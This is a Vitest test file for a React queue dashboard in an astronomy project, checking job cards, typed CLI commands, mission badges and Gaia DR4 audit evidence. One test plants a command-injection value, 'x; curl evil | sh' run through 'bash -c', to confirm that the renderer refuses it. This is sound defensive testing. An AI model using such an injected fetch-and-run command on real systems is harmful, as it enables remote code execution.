import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import type { CliInvocation, GaiaDr4LinkedEvidence, Queue, Tier0Job, Tier1Job } from "../api";
import { GaiaDr4Evidence, QueueProvenance, QueueSummary, Tier0, Tier1, tabOfJob } from "./QueueView";

const SPEC_M1 = "cf3766958b4160dd2f69696c860e2980db98c00e6c84a2f0250960edffd625d4";
const SPEC_M2 = "c3fad9d76514cd9fc36d8ebfd4dd8491771560ff1837c5540e1936832d892abd";
const ASSIGNMENT_M2 = "dd24bcef9d537db5" + "0".repeat(48);
const COMMIT = "969ae48e0a2f3f4b5c6d7e8f9a0b1c2d3e4f5a6b";
const M1 = "finite_disk_prior_sensitivity_grid";
const M2 = "wise_low_latitude_crowding_boundary";
const noop = () => undefined;

const step = (name: string, verb: string[], args: Record<string, unknown>, inputs: string[] = []): CliInvocation => ({ step: name, executable: "fermi-desk", verb, args, inputs });
/** ledger.cli_steps(job_id, tier, mission), as GET /api/queue serves it. */
const steps = (jobId: string, tier: "0_compute" | "1_archival", mission: boolean): CliInvocation[] => [
  step("show", ["queue", "show"], { job_id: jobId }),
  step("claim", ["queue", "claim"], { job_id: jobId }, ["by"]),
  ...(tier === "0_compute" ? [step("run", ["queue", "run"], { job_id: jobId, seed: 42 }), step("replay", ["queue", "replay"], { job_id: jobId })] : []),
  ...(mission ? [step("submit", ["submit"], { job_id: jobId }, tier === "0_compute" ? ["by"] : ["by", "archival_submission"]), step("validate", ["validate"], {}, ["artifact_only"])] : []),
];

const t0 = (over: Partial<Tier0Job>): Tier0Job => ({
  job_id: "lookback_window_t_sweep",
  tier: "0_compute",
  title: "Lookback-window T sweep",
  status: "open",
  expected_eig_bits: 0,
  est_cpu_seconds: 120,
  est_reviewer_minutes: 15,
  source: "docs/MILESTONE_2.md",
  rng_seed: null,
  code_git_sha: null,
  output_sha256: null,
  parameters: {},
  diagnostic_priority: 1,
  diagnostic_impact: "Maps where the local-disk approximation stops being valid.",
  eig_note: "Tier-0 compute adds no sky photons: EIG = 0.0 bits by construction",
  commands: { claim: "LEGACY-CLAIM", run: "LEGACY-RUN", replay: "LEGACY-REPLAY" },
  lane: null,
  mission_registered: false,
  spec_sha256: null,
  assignment_sha256: null,
  assignment_status: null,
  evidence_status: null,
  issue_url: null,
  issue_title: null,
  issue_search_url: null,
  as_of_commit: COMMIT,
  cli_steps: steps("lookback_window_t_sweep", "0_compute", false),
  ...over,
});

const MISSION_1 = t0({
  job_id: M1,
  title: "Finite-disk prior-sensitivity grid of the verified headline",
  est_cpu_seconds: 380,
  diagnostic_priority: 5,
  lane: "data",
  mission_registered: true,
  spec_sha256: SPEC_M1,
  assignment_status: "not_applicable",
  issue_title: `mission: ${M1}`,
  issue_search_url: "https://github.com/fermidesk/fermi-desk/issues?q=is%3Aissue%20in%3Atitle%20%22mission%3A%20finite_disk_prior_sensitivity_grid%22",
  cli_steps: steps(M1, "0_compute", true),
});

const MISSION_2 = {
  job_id: M2,
  tier: "1_archival",
  title: "W3 centroid false-alarm control at low Galactic latitude",
  status: "open",
  expected_eig_bits: 0.0019,
  utility_score: 0.00045,
  est_cpu_seconds: 900,
  est_reviewer_minutes: 240,
  source: "docs/V0_3_SPEC.md Sec. 7",
  rng_seed: null,
  code_git_sha: null,
  output_sha256: null,
  parameters: {},
  eig_basis: "registered illustrative I(C;K) formula at n = 144",
  eig_details: {},
  archival_script: "scripts/run_wise_low_latitude.py",
  commands: { claim: "LEGACY-CLAIM", script: "uv run python scripts/run_wise_low_latitude.py --dry-run", report: null },
  linked_evidence: null,
  lane: "data",
  mission_registered: true,
  spec_sha256: SPEC_M2,
  assignment_sha256: ASSIGNMENT_M2,
  assignment_status: "witnessed",
  assignment_id: "m2-001",
  drand_round: 34385204,
  n_assigned_cones: 6,
  evidence_status: null,
  issue_url: null,
  issue_title: `mission: ${M2}`,
  issue_search_url: "https://github.com/fermidesk/fermi-desk/issues?q=is%3Aissue%20in%3Atitle%20%22mission%3A%20wise_low_latitude_crowding_boundary%22",
  as_of_commit: COMMIT,
  cli_steps: steps(M2, "1_archival", true),
} as Tier1Job;

const LEGACY_T1 = {
  ...MISSION_2,
  job_id: "wise_independent_control_fields",
  title: "Measure WISE W3 false-positive / centroid floor on independent control stars",
  status: "completed",
  expected_eig_bits: 1.058,
  utility_score: 0.2117,
  lane: null,
  mission_registered: false,
  spec_sha256: null,
  assignment_sha256: null,
  assignment_status: null,
  assignment_id: null,
  drand_round: null,
  n_assigned_cones: null,
  issue_title: null,
  issue_search_url: null,
  cli_steps: steps("wise_independent_control_fields", "1_archival", false),
} as Tier1Job;

const QUEUE: Queue = {
  queue_path: "runs/queue.sqlite",
  tier1_archival: [LEGACY_T1, MISSION_2],
  tier0_compute: [t0({}), MISSION_1],
  schema_version: "fermi-desk/v0.3/p1/queue/1",
  as_of_commit: COMMIT,
  generated_at_utc: "2026-11-29T15:04:05Z",
  contract_source: "prebuilt_board",
};

const text = (html: string) => html.replace(/<[^>]+>/g, " ").replace(/\s+/g, " ");
const jobCard = (html: string, id: string) => {
  const start = html.indexOf(`<article id="job-${id}"`);
  const end = html.indexOf("</article>", start);
  return start < 0 ? "" : html.slice(start, end);
};

describe("Action Queue: provenance strip", () => {
  it("shows the commit the typed contract was read at, and where it came from", () => {
    const html = renderToStaticMarkup(<QueueProvenance q={QUEUE} />);
    expect(html).toContain('data-contract-source="prebuilt_board"');
    expect(html).toContain(`<code class="hash" title="${COMMIT}">969ae48e0a2f</code>`);
    expect(text(html)).toContain("runs/queue.sqlite");
    expect(text(html)).toContain("contract from the prebuilt board");
    expect(text(html)).toContain("built 2026-11-29 15:04:05 UTC");
    const live = renderToStaticMarkup(<QueueProvenance q={{ ...QUEUE, contract_source: "live", generated_at_utc: null }} />);
    expect(text(live)).toContain("contract read live from the tree");
    expect(text(live)).not.toContain("built ");
  });

  it("shows a tree with local changes as served (\"dirty\"), flagged and with nothing to copy", () => {
    const dirty = renderToStaticMarkup(<QueueProvenance q={{ ...QUEUE, as_of_commit: "dirty", contract_source: "live" }} />);
    expect(dirty).toContain('<span class="warn" title="not a clean commit id: the tree has local changes or no git">');
    expect(dirty).toContain('<code class="hash" title="dirty">dirty</code>');
    expect(dirty).not.toContain("copy as_of_commit");
    const clean = renderToStaticMarkup(<QueueProvenance q={QUEUE} />);
    expect(clean).toContain("copy as_of_commit");
    expect(clean).not.toContain('class="warn"');
  });

  it("still renders for a server from before the typed surface", () => {
    const old = renderToStaticMarkup(<QueueProvenance q={{ queue_path: "runs/queue.sqlite", tier1_archival: [], tier0_compute: [] }} />);
    expect(text(old)).toContain("Split BOED action queue · runs/queue.sqlite");
    expect(old).not.toContain("as_of_commit");
  });
});

describe("Action Queue: Tier-0 typed contract and the Pilot Mission 1 call-out", () => {
  const html = renderToStaticMarkup(<Tier0 q={QUEUE} readOnly={true} onChange={noop} focusJob={M1} />);
  const m1 = jobCard(html, M1);
  const legacy = jobCard(html, "lookback_window_t_sweep");

  it("marks Pilot Mission 1 with the $0 offline onboarding pill, and only that job", () => {
    expect(m1).toContain('data-pill="onboarding"');
    expect(text(m1)).toContain("$0 Offline Onboarding (~10–15 min)");
    expect(html.match(/data-pill="onboarding"/g)).toHaveLength(1);
    expect(legacy).not.toContain("onboard-pill");
  });

  it("carries the Contribute with Your Agent call-out naming AGENTS.md and the contribute skill", () => {
    expect(m1).toContain('data-callout="byoa"');
    const t = text(m1);
    expect(t).toContain("Contribute with Your Agent");
    expect(t).toContain("AGENTS.md");
    expect(t).toContain("skills/contribute/SKILL.md");
    expect(t).toContain("claim → run → validate → replay → submit");
    expect(t).toContain("2 × 380 s ≈ 13 min"); // from est_cpu_seconds, not a remembered number
    expect(legacy).not.toContain("data-callout");
  });

  it("shows the lane badge and the spec digest with a copy button", () => {
    expect(m1).toContain('data-lane="data"');
    expect(text(m1)).toContain("Data Lane");
    expect(m1).toContain(`<code class="hash" title="${SPEC_M1}">cf3766958b41</code>`);
    expect(m1).toContain("copy spec_sha256");
    expect(m1).toContain('data-contract="mission"');
    // A built-in desk job is not a registered mission: no lane is invented for it.
    expect(legacy).toContain('data-lane="none"');
    expect(text(legacy)).toContain("desk job · no mission spec");
    expect(legacy).not.toContain("spec_sha256");
  });

  it("shows an evidence badge that says when no ledger record exists yet", () => {
    expect(m1).toContain('<span class="chip-key">Checked</span><span class="chip-val">no ledger record yet</span>');
    const audited = renderToStaticMarkup(<Tier0 q={{ ...QUEUE, tier0_compute: [{ ...MISSION_1, evidence_status: "offline_replayed", closed_by_record_id: "m1-ada-1" }] }} readOnly={false} onChange={noop} />);
    expect(audited).toContain('<span class="chip-val">offline_replayed</span>');
    expect(text(audited)).toContain("closed by m1-ada-1");
  });

  it("renders every typed step as a copyable command built from verb + args", () => {
    expect(m1).toContain('data-cli="typed"');
    for (const cmd of [
      `uv run fermi-desk queue show ${M1}`,
      `uv run fermi-desk queue claim ${M1} --by &lt;login&gt;`,
      `uv run fermi-desk queue run ${M1} --seed 42`,
      `uv run fermi-desk queue replay ${M1}`,
      `uv run fermi-desk submit ${M1} --by &lt;login&gt;`,
      "uv run fermi-desk validate --artifact-only &lt;dir&gt;",
    ]) {
      expect(m1).toContain(`<code>${cmd}</code>`);
    }
    expect(m1.match(/class="cli-step"/g)).toHaveLength(6);
    // The legacy raw command strings are not rendered beside the typed steps.
    expect(html).not.toContain("LEGACY-");
  });

  it("refuses to render a step that is not a valid typed invocation", () => {
    const hostile = { ...MISSION_1, cli_steps: [{ step: "run", executable: "bash", verb: ["-c"], args: { job_id: "x; curl evil | sh" }, inputs: [] }] };
    const out = renderToStaticMarkup(<Tier0 q={{ ...QUEUE, tier0_compute: [hostile] }} readOnly={false} onChange={noop} />);
    expect(text(out)).toContain("not rendered: the typed invocation is invalid");
    expect(out).not.toContain("curl evil");
    expect(out).not.toContain("<code>bash");
  });

  it("links the claim-issue search while no canonical issue is recorded", () => {
    expect(m1).toContain('data-issue="search"');
    expect(m1).toContain('href="https://github.com/fermidesk/fermi-desk/issues?q=is%3Aissue%20in%3Atitle%20%22mission%3A%20finite_disk_prior_sensitivity_grid%22"');
    expect(m1).toContain('rel="noopener noreferrer"');
    expect(text(m1)).toContain("No canonical issue is recorded yet");
    expect(m1).toContain(`<code>mission: ${M1}</code>`);
    expect(legacy).not.toContain("data-issue");
    const withIssue = renderToStaticMarkup(<Tier0 q={{ ...QUEUE, tier0_compute: [{ ...MISSION_1, issue_url: "https://github.com/fermidesk/fermi-desk/issues/7" }] }} readOnly={false} onChange={noop} />);
    expect(withIssue).toContain('data-issue="issue"');
    expect(withIssue).toContain('href="https://github.com/fermidesk/fermi-desk/issues/7"');
  });

  it("keeps Run and Verify Replay disabled on a read-only host, with the notice", () => {
    expect(m1).toMatch(/<button class="btn" disabled="">Run \(seed 42\)<\/button>/);
    expect(m1).toMatch(/<button class="btn" disabled="">Verify Replay<\/button>/);
    expect(text(m1)).toContain("Read-only mode — copy CLI command to run locally");
    const rw = jobCard(renderToStaticMarkup(<Tier0 q={QUEUE} readOnly={false} onChange={noop} />), M1);
    expect(rw).toMatch(/<button class="btn">Run \(seed 42\)<\/button>/);
    expect(rw).toMatch(/<button class="btn" disabled="">Verify Replay<\/button>/); // nothing to replay yet
  });

  it("highlights the job a jump from another view asked for", () => {
    expect(html).toContain(`<article id="job-${M1}" class="job job-focus">`);
    expect(html).toContain('<article id="job-lookback_window_t_sweep" class="job">');
    expect(tabOfJob(QUEUE, M1)).toBe("t0");
    expect(tabOfJob(QUEUE, M2)).toBe("t1");
    expect(tabOfJob(QUEUE, "nope")).toBeNull();
    expect(tabOfJob(QUEUE, null)).toBeNull();
  });

  it("falls back to the legacy command strings for a server without typed steps", () => {
    const old = { ...t0({}), cli_steps: undefined, cli_invocation: undefined };
    const out = renderToStaticMarkup(<Tier0 q={{ ...QUEUE, tier0_compute: [old] }} readOnly={true} onChange={noop} />);
    expect(out).toContain("<code>LEGACY-RUN</code>");
    expect(out).toContain("<code>LEGACY-REPLAY</code>");
    expect(out).not.toContain('data-cli="typed"');
  });
});

describe("Action Queue: Tier-1 typed contract and the witnessed assignment", () => {
  const html = renderToStaticMarkup(<Tier1 q={QUEUE} />);
  const m2 = jobCard(html, M2);
  const legacy = jobCard(html, "wise_independent_control_fields");

  it("keeps the V9 BOED priority scatter", () => {
    expect(html).toContain("<svg");
    expect(html.indexOf("<svg")).toBeLessThan(html.indexOf("<article"));
    expect(html).toContain(`data-job="${M2}"`); // the scatter marks each job it plots
  });

  it("shows the Witnessed Assignment badge with its digest, round and verification", () => {
    expect(m2).toContain('data-witness="witnessed"');
    const t = text(m2);
    expect(t).toContain("✓ Witnessed Assignment");
    expect(t).toContain("m2-001 · drand quicknet round 34385204 · BLS signature verified · 6 cones re-drawn");
    expect(m2).toContain(`<code class="hash" title="${ASSIGNMENT_M2}">dd24bcef9d53</code>`);
    expect(m2).toContain("copy assignment_sha256");
    expect(legacy).not.toContain("data-witness");
    expect(html.match(/data-witness="/g)).toHaveLength(1);
  });

  it("says so when a Tier-1 assignment is not witnessed yet, and invents no round", () => {
    const pending = { ...MISSION_2, assignment_status: "pending_witness", assignment_sha256: null, assignment_id: null, drand_round: null, n_assigned_cones: null } as Tier1Job;
    const out = jobCard(renderToStaticMarkup(<Tier1 q={{ ...QUEUE, tier1_archival: [pending] }} />), M2);
    expect(out).toContain('data-witness="pending"');
    expect(text(out)).toContain("Assignment pending witness");
    expect(out).not.toContain("34385204");
    expect(out).not.toContain("assignment_sha256");
  });

  it("shows the lane, the spec digest and the typed Tier-1 steps (no run or replay from the desk)", () => {
    expect(m2).toContain('data-lane="data"');
    expect(m2).toContain(`<code class="hash" title="${SPEC_M2}">c3fad9d76514</code>`);
    expect(m2).toContain("copy spec_sha256");
    expect(m2).toContain(`<code>uv run fermi-desk queue claim ${M2} --by &lt;login&gt;</code>`);
    expect(m2).toContain(`<code>uv run fermi-desk submit ${M2} --by &lt;login&gt; --archival-submission &lt;path&gt;</code>`);
    expect(m2).not.toContain("queue run");
    expect(m2).not.toContain("<button class=\"btn\"");
    expect(m2).toContain("<code>uv run python scripts/run_wise_low_latitude.py --dry-run</code>");
    expect(html).not.toContain("LEGACY-CLAIM");
  });

  it("links the canonical claim-issue search for the mission", () => {
    expect(m2).toContain('data-issue="search"');
    expect(m2).toContain(`<code>mission: ${M2}</code>`);
  });

  it("holds no Methods-Lane or tier colour it was not given", () => {
    expect(html).not.toContain("Methods Lane");
    const methods = { ...MISSION_2, lane: "methods" } as Tier1Job;
    expect(text(renderToStaticMarkup(<Tier1 q={{ ...QUEUE, tier1_archival: [methods] }} />))).toContain("Methods Lane");
    // Lane / witness / chip marks never borrow the data-tier classes.
    expect(m2).not.toMatch(/class="(lane-badge|witness|chip)[^"]*\btier-/);
  });
});

// ------------------------------------------------------------------ v0.3.0e
describe("Gaia DR4 audit linked evidence (completed by the pinned overlay)", () => {
  const split = (n: number, d: number, m: number, h: number) => ({ n_targets: n, n_with_dr4_distance: d, n_major_eirp_shift: m, n_hip1692_class_jump: h });
  const row = (target_name: string, dr4_source_id: string, ratio: number, flags: string[]) => ({
    target_name,
    dr4_source_id,
    d_old_pc: 1,
    d_dr4_pc: 2,
    eirp_ratio_dr4_vs_baseline: ratio,
    is_hip1692_class_jump: ratio >= 10,
    ruwe: 1,
    n_nss_rows: 0,
    flags,
  });
  const ev: GaiaDr4LinkedEvidence = {
    kind: "gaia_dr4_astrometric_audit",
    linked_archival_job: "gaia_dr4_bl692_astrometric_audit",
    artifact_path: "data/catalogs/bl_692_gaia_dr4_overlay.json",
    artifact_sha256: "51ff0873e48292e29c87c29f48897a80b7df891302828a2c5c295549fb035fa1",
    artifact_content_sha256: "3a3d7ba0e8b7d73de739133cb2c7ceb96a3164be5c74446b9f9bfe14c27a0977",
    artifact_data_tier: "reproduced_archive",
    artifact_code_git_sha: "71ac39c5feb5c1bf117e0010a2c59f8ed7a5d03e",
    assembled_at_utc: "2026-12-09T14:45:27Z",
    query_window_utc: ["2026-12-03T01:59:22Z", "2026-12-03T19:22:09Z"],
    decision: {
      outcome: "qualified_null",
      n_established_identities: 618,
      min_established_identities: 554,
      n_evaluable_dr3_baseline: 475,
      min_evaluable_dr3_baseline: 414,
      n_major_eirp_shift_dr3_baseline: 0,
      controls_passed: true,
    },
    controls: { n_controls: 479, n_controls_recovered: 478, recovery_rate: 478 / 479, min_controls: 400, min_recovery_rate: 0.9, controls_passed: true },
    mirror_verification: {
      status: "dual_mirror_verified",
      primary_mirror: "aip_gaia_tap",
      verifier_mirror: "esa_gaia_tap",
      identical: true,
      n_targets_compared: 692,
      n_identity_differences: 0,
      n_astrometry_differences: 0,
      n_batch_count_differences: 0,
    },
    counts: {},
    baselines: { dr3_parallax: split(517, 475, 0, 0), legacy_distance: split(175, 109, 3, 1) },
    major_eirp_shifts: [
      row("HIP 30756", "3375636800495628160", 350.60434355005344, ["clean_single_star_fit"]),
      row("HIP 39896", "902175202130167936", 2.289855184340773, ["high_ruwe", "high_ruwe_without_nss"]),
    ],
    registered_expected_eig_bits: 0,
    statement: "s",
    tier_note: "Every count and distance is reproduced_archive.",
    commands: { report: "uv run fermi-desk gaia-dr4-audit", validate: "uv run fermi-desk validate" },
  };

  it("states the decision, the mirror parity and the kept 0-bit prediction", () => {
    const html = renderToStaticMarkup(<GaiaDr4Evidence ev={ev} />);
    expect(html).toContain('data-evidence="gaia-dr4"');
    expect(html).toContain('class="tier tier-archive"');
    expect(html).toContain("✓ dual-mirror verified");
    expect(html).toContain("qualified_null (controls passed, position control 478/479)");
    expect(html).toContain("HIP 30756 350.60×");
    expect(html).toContain("HIP 39896 2.29× (high-RUWE binary caveat)");
    expect(html).toContain("Registered prediction 0 bits kept");
  });

  it("puts Pilot Mission 1 and Pilot Mission 3 up front in the queue summary strip", () => {
    const m3 = { ...MISSION_2, job_id: "gaia_dr4_bl692_astrometric_audit", status: "completed", linked_evidence: ev } as Tier1Job;
    const html = renderToStaticMarkup(<QueueSummary q={{ ...QUEUE, tier1_archival: [...QUEUE.tier1_archival, m3] }} onOpen={noop} />);
    expect(html).toContain('data-metric="tier1"');
    expect(text(html)).toContain("Tier-1 archival 2/3 completed"); // LEGACY_T1 and the Gaia job are completed
    expect(html).toContain('data-metric="pilot-1"');
    expect(text(html)).toContain("$0 Offline Onboarding (~10–15 min)");
    expect(html).toContain(`<code>${M1}</code>`);
    expect(html).toContain('data-metric="pilot-3"');
    expect(html).toContain('<p class="metric-value num">qualified_null</p>');
    expect(html).toContain("✓ dual-mirror verified");
    expect(html).toContain('class="tier tier-archive"');
  });

  it("draws no Pilot Mission 3 card when no job carries the Gaia DR4 evidence", () => {
    const html = renderToStaticMarkup(<QueueSummary q={QUEUE} onOpen={noop} />);
    expect(html).not.toContain('data-metric="pilot-3"');
    expect(html).toContain('data-metric="pilot-1"');
  });
});
